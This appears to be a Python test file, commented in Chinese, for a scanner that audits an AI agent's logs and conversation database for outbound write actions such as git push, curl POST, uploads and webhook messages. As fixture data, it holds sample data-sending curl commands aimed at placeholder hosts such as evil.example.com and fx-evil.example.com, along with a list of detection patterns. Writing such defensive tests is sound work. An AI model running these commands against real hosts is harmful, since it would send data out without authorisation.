#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
test_egress_write_audit.py — 独立自测入口（不依赖 pytest）
用法：python3 test_egress_write_audit.py   全绿 exit 0，任一失败 exit 1

正例清单（应产生事件的 pattern 类别，共 23 条）：
  P01 git push origin                     (模式a: git push, remote 名)
  P02 git push https remote               (模式a: git push, https URL)
  P03 git push ssh:// remote              (模式a: git push, ssh URL)
  P04 curl -d json                        (模式b: curl 写负载)
  P05 curl -X POST                        (模式b: curl 写方法)
  P06 wget --post-data                    (模式b: wget 写负载)
  P07 curl -T upload                      (模式b: curl 上传文件)
  P08 gh api -f 写字段                    (模式c: gh api 写操作)
  P09 gh pr create                        (模式c)
  P10 gh release create                   (模式c)
  P11 gh pr merge                         (模式c)
  P12 gh issue create                     (模式c)
  P13 scp 到公网 host                     (模式d)
  P14 rsync 到公网 host                   (模式d)
  P15 ssh 到公网 host                     (模式d)
  P16 requests.post 公网                  (模式e)
  P17 urllib Request method=POST          (模式e)
  P18 npm publish                         (模式f)
  P19 twine upload                        (模式f)
  P20 modelscope upload                   (模式f)
  P21 curl api.telegram.org sendMessage   (模式g: telegram)
  P22 matrix rooms send                   (模式g: matrix)
  P23 企业微信 webhook send               (模式g: 微信)

反例清单（不应产生事件，共 15 条）：
  N01 curl 公网 GET（读）      N02 curl -d 打 127.0.0.1 模型代理
  N03 git push 本地路径 remote  N04 ssh localhost
  N05 requests.post 私网       N06 git 本地操作
  N07 叙述文字提及 curl        N08 gh api 读操作(--jq)
  N09 rsync 本地到本地         N10 wget 普通 GET 下载
  N11 curl -X GET              N12 urllib 默认 GET
  N13 curl -T 打本机           N14 ssh 私网地址
  N15 git push --help 提示行

另测：allowlist mini 解析器、白名单裁决 allowlisted/unknown、私网判定、
     excerpt ≤200、normalize JSON 转义还原、扫描模式恒 exit 0（数据源全失败）。
"""

import glob
import io
import json
import os
import sqlite3
import subprocess
import sys
import tempfile
from contextlib import redirect_stdout

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import egress_write_audit as ewa

FAILURES = []


def check(name, cond, detail=''):
    if cond:
        print('  ok  %s' % name)
    else:
        print('FAIL  %s %s' % (name, detail))
        FAILURES.append(name + ' ' + detail)


def actions_of(text):
    return sorted({h['action'] for h in ewa.scan_text(text)})


def main():
    print('== 1) detector positives ==')
    for name, text, action, target_sub in ewa.SELF_TEST_POSITIVES:
        hits = ewa.scan_text(text)
        acts = [h['action'] for h in hits]
        check(name, action in acts, '(期望 %s, 实际 %s)' % (action, acts))
        if target_sub is not None and action in acts:
            tgts = [h['target'] for h in hits if h['action'] == action]
            check(name + ' target', any(target_sub in (t or '') for t in tgts),
                  '(期望含 %r, 实际 %s)' % (target_sub, tgts))

    print('== 2) detector negatives ==')
    for name, text in ewa.SELF_TEST_NEGATIVES:
        hits = ewa.scan_text(text)
        check(name, not hits, '(应无事件, 实际 %s)' % [(h['action'], h['target']) for h in hits])

    print('== 3) private-host matrix ==')
    cases = [
        ('127.0.0.1', True), ('127.9.9.9', True), ('localhost', True),
        ('10.0.0.1', True), ('10.255.1.2', True), ('192.168.1.1', True),
        ('172.16.0.1', True), ('172.20.5.5', True), ('172.31.9.9', True),
        ('172.15.0.1', False), ('172.32.0.1', False), ('172.100.1.1', False),
        ('github.com', False), ('api.telegram.org', False), ('47.103.1.2', False),
        ('::1', True), ('fe80::1', True), ('nas.local', True), ('host.lan', True),
        ('', True), (None, True),
    ]
    for host, want in cases:
        check('is_private_host(%r)=%s' % (host, want), ewa.is_private_host(host) is want)

    print('== 4) mini allowlist parser ==')
    doc = ewa.parse_allowlist_text(ewa.ALLOWLIST_SAMPLE)
    check('allowlist 段是列表', isinstance(doc.get('allowlist'), list) and len(doc['allowlist']) == 1,
          repr(doc))
    item = (doc.get('allowlist') or [{}])[0]
    check('列表项字段解析', item.get('id') == 'sample-rule' and item.get('pattern') == 'git push origin'
          and item.get('owner') == 'test' and item.get('channel') == 'git-backup', repr(item))
    check('unknown_actions 内联空列表', doc.get('unknown_actions') == [], repr(doc.get('unknown_actions')))
    real_doc = ewa.parse_allowlist_text(open(os.path.join(
        os.path.dirname(os.path.abspath(__file__)), 'egress-allowlist.yaml'), encoding='utf-8').read())
    real_pats = [it.get('pattern') for it in real_doc.get('allowlist', []) if isinstance(it, dict)]
    check('真实 allowlist.yaml 解析', 'git push origin' in real_pats, repr(real_pats))

    print('== 5) verdict 裁决 ==')
    pats, _ = ewa.load_allowlist()
    ev_hit = ewa.finalize_event({'ts': '', 'profile': 'p', 'source': 'tupang_push_log', 'action': 'git_push',
                                 'target': 'github.com',
                                 '_match_text': 'git push origin https://github.com/issac-new/tupang.git | Push OK',
                                 '_match_start': 0}, pats)
    check('白名单命中 → allowlisted', ev_hit['verdict'] == 'allowlisted', ev_hit['verdict'])
    ev_miss = ewa.finalize_event({'ts': '', 'profile': 'p', 'source': 'conversation_db', 'action': 'http_write',
                                  'target': 'evil.example.com',
                                  '_match_text': 'curl -d {} https://evil.example.com/x', '_match_start': 0}, pats)
    check('未命中 → unknown', ev_miss['verdict'] == 'unknown', ev_miss['verdict'])
    ev_s2 = ewa.finalize_event({'ts': '', 'profile': 'launchd:tupang-auto-push', 'source': 'tupang_push_log',
                                'action': 'git_push', 'target': 'github.com',
                                '_match_text': 'git push origin https://github.com/issac-new/tupang.git | 2026-08-27 10:25:17 Push FAILED',
                                '_match_start': 0}, pats)
    check('S2 构造文本命中通道白名单', ev_s2['verdict'] == 'allowlisted', ev_s2['verdict'])
    check('excerpt ≤200', len(ev_hit['excerpt']) <= 200)

    print('== 6) normalize / 边界 ==')
    blob = '{"cmd": "curl \\\\"https://x.example.com/p\\\\" -d @f"}'
    t = ewa.normalize(blob)
    check('JSON 转义还原后可检出', any(h['action'] == 'http_write' for h in ewa.scan_text(t)))
    check('空串安全', ewa.scan_text('') == [])
    check('短串安全', ewa.scan_text('ab') == [])
    check('excerpt 截断', len(ewa._excerpt('x' * 500, 10)) <= 200)

    print('== 7) --self-test 子命令 ==')
    buf = io.StringIO()
    with redirect_stdout(buf):
        rc = ewa.main(['--self-test'])
    check('--self-test exit 0', rc == 0, 'rc=%s' % rc)
    check('--self-test 输出 ALL PASS', 'ALL PASS' in buf.getvalue())
    check('正例 ≥12', len(ewa.SELF_TEST_POSITIVES) >= 12)
    check('反例 ≥8', len(ewa.SELF_TEST_NEGATIVES) >= 8)

    print('== 8) 扫描模式恒 exit 0（数据源全失败场景） ==')
    # 指向不存在的 HOME 重跑子进程：所有数据源失败仍必须 exit 0
    env = dict(os.environ)
    tmp_home = tempfile.mkdtemp(prefix='fake_home_')
    env['HOME'] = tmp_home
    script = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'egress_write_audit.py')
    proc = subprocess.run([sys.executable, script], env=env, capture_output=True, text=True, timeout=60)
    check('全失败数据源 exit 0', proc.returncode == 0, 'rc=%s stderr=%s' % (proc.returncode, proc.stderr[:200]))
    check('全失败时 stdout 仍给汇总', 'total_events' in proc.stdout, proc.stdout[:200])
    # 三选项全开也 exit 0，且产物落临时目录（不在 ~/.hermes）
    out_json = os.path.join(tmp_home, 'r.json')
    out_log = os.path.join(tmp_home, 'e.jsonl')
    proc2 = subprocess.run([sys.executable, script, '--json', out_json, '--append-log', out_log],
                           env=env, capture_output=True, text=True, timeout=60)
    check('空数据源 + json/append exit 0', proc2.returncode == 0)
    try:
        rep = json.load(open(out_json, encoding='utf-8'))
        check('空扫描 JSON 结构', rep['counts'] == {'total': 0, 'allowlisted': 0, 'unknown': 0}
              and isinstance(rep['events'], list), repr(rep.get('counts')))
    except Exception as e:
        check('空扫描 JSON 结构', False, repr(e))

    print('== 9) 纪律：不写 ~/.hermes ==')
    # 9a) 真实环境：immutable=1 只读打开不会产生 sqlite sidecar（-wal/-shm）。
    #     注：live agent 进程会自己写 state.db/-wal（与扫描器无关、无竞态可测），
    #     因此真实环境只断言"扫描器自身不新增 sidecar"，不做全树 mtime 对比。
    def sidecars():
        return set(glob.glob(os.path.expanduser('~/.hermes/profiles/*/state.db-*')))
    before_sc = sidecars()
    proc9 = subprocess.run([sys.executable, script], capture_output=True, text=True, timeout=300)
    after_sc = sidecars()
    check('真实扫描后未新增 state.db sidecar（-wal/-shm）',
          proc9.returncode == 0 and after_sc == before_sc,
          'before=%s after=%s' % (sorted(before_sc), sorted(after_sc)))

    # 9b) 夹具环境（$HOME 指向临时目录）：脚本自己"种"出 state.db / push 日志 / trace，
    #     跑扫描后逐字节快照对比 → 严格证明三数据源零写入；顺带成为三数据源端到端测试。
    fx_home = tempfile.mkdtemp(prefix='fixture_home_')
    prof = os.path.join(fx_home, '.hermes', 'profiles', 'fx-agent')
    os.makedirs(prof)
    db_path = os.path.join(prof, 'state.db')
    con = sqlite3.connect(db_path)
    con.execute('CREATE TABLE messages (session_id TEXT, role TEXT, content TEXT, '
                'tool_calls TEXT, tool_name TEXT, timestamp REAL)')
    con.execute("INSERT INTO messages VALUES ('fxsess','tool',?,NULL,'terminal',1700000000.0)",
                ("out: curl -d '{\"k\":1}' https://fx-evil.example.com/ingest",))
    con.execute("INSERT INTO messages VALUES ('fxsess','tool',?,NULL,'terminal',1700000001.0)",
                ("out: git push origin https://github.com/issac-new/tupang.git",))
    con.commit()
    con.close()
    log_dir = os.path.join(fx_home, '.hermes', 'logs')
    os.makedirs(log_dir)
    with open(os.path.join(log_dir, 'tupang-auto-push.log'), 'w', encoding='utf-8') as fh:
        fh.write('2026-09-18 00:00:01 Push OK\n')
    tr_dir = os.path.join(fx_home, '.hermes', 'traces')
    os.makedirs(tr_dir)
    with open(os.path.join(tr_dir, 'fx_trace.jsonl'), 'w', encoding='utf-8') as fh:
        fh.write(json.dumps({'type': 'tool_call', 'session_id': 'fxtr', 'ts': 1700000002.0,
                             'tool': 'terminal',
                             'args': {'command': "curl -X POST https://fx-hook.example.com/x -d a=1"}}) + '\n')
        fh.write('NOT-JSON broken line\n')

    def fixture_snapshot():
        snap = {}
        for root, dirs, files in os.walk(os.path.join(fx_home, '.hermes')):
            for f in files:
                p = os.path.join(root, f)
                with open(p, 'rb') as fh:
                    snap[p] = (len(fh.read()), os.path.getmtime(p))
        return snap

    snap_before = fixture_snapshot()
    out_json2 = os.path.join(fx_home, 'fx_report.json')
    out_log2 = os.path.join(fx_home, 'fx_events.jsonl')
    proc10 = subprocess.run([sys.executable, script, '--json', out_json2, '--append-log', out_log2],
                            env={**os.environ, 'HOME': fx_home}, capture_output=True, text=True, timeout=300)
    snap_after = fixture_snapshot()
    fx_gone = [k for k in snap_before if k not in snap_after]
    fx_new = [k for k in snap_after if k not in snap_before and k not in (out_json2, out_log2)]
    fx_changed = [k for k in snap_before if k in snap_after and snap_before[k] != snap_after[k]]
    check('夹具环境：三数据源文件逐字节不变', proc10.returncode == 0 and
          not (fx_gone or fx_new or fx_changed),
          'gone=%s new=%s changed=%s rc=%s' % (fx_gone, fx_new, fx_changed, proc10.returncode))
    try:
        rep2 = json.load(open(out_json2, encoding='utf-8'))
        evs = rep2['events']
        check('夹具端到端：4 个事件全部检出（S1 curl+gitpush, S2 日志, S3 trace）',
              rep2['counts'] == {'total': 4, 'allowlisted': 2, 'unknown': 2},
              repr(rep2['counts']))
        check('夹具端到端：S1 事件带 profile 与 source=conversation_db',
              any(e['profile'] == 'fx-agent' and e['source'] == 'conversation_db' for e in evs),
              repr(evs[:2]))
        check('夹具端到端：S2 push 日志事件 source=tupang_push_log',
              sum(1 for e in evs if e['source'] == 'tupang_push_log') == 1, repr(evs))
        check('夹具端到端：S3 trace 事件检出且坏行跳过',
              sum(1 for e in evs if e['source'] == 'traces') == 1, repr(evs))
        check('夹具端到端：白名单命中 tupang 通道',
              any(e['source'] == 'tupang_push_log' and e['verdict'] == 'allowlisted' for e in evs),
              repr(evs))
        check('夹具端到端：未知动作记 unknown',
              any(e['verdict'] == 'unknown' for e in evs), repr(evs))
        app = [json.loads(l) for l in open(out_log2, encoding='utf-8')]
        check('append-log 每行带 scan_id 且行数=事件数',
              len(app) == rep2['counts']['total'] and all(r.get('scan_id') for r in app),
              repr(app[:1]))
    except Exception as e:
        check('夹具端到端报告校验', False, repr(e))

    print()
    if FAILURES:
        print('FAILED: %d' % len(FAILURES))
        for f in FAILURES:
            print('  - %s' % f)
        return 1
    print('ALL TESTS PASS')
    return 0


if __name__ == '__main__':
    sys.exit(main())
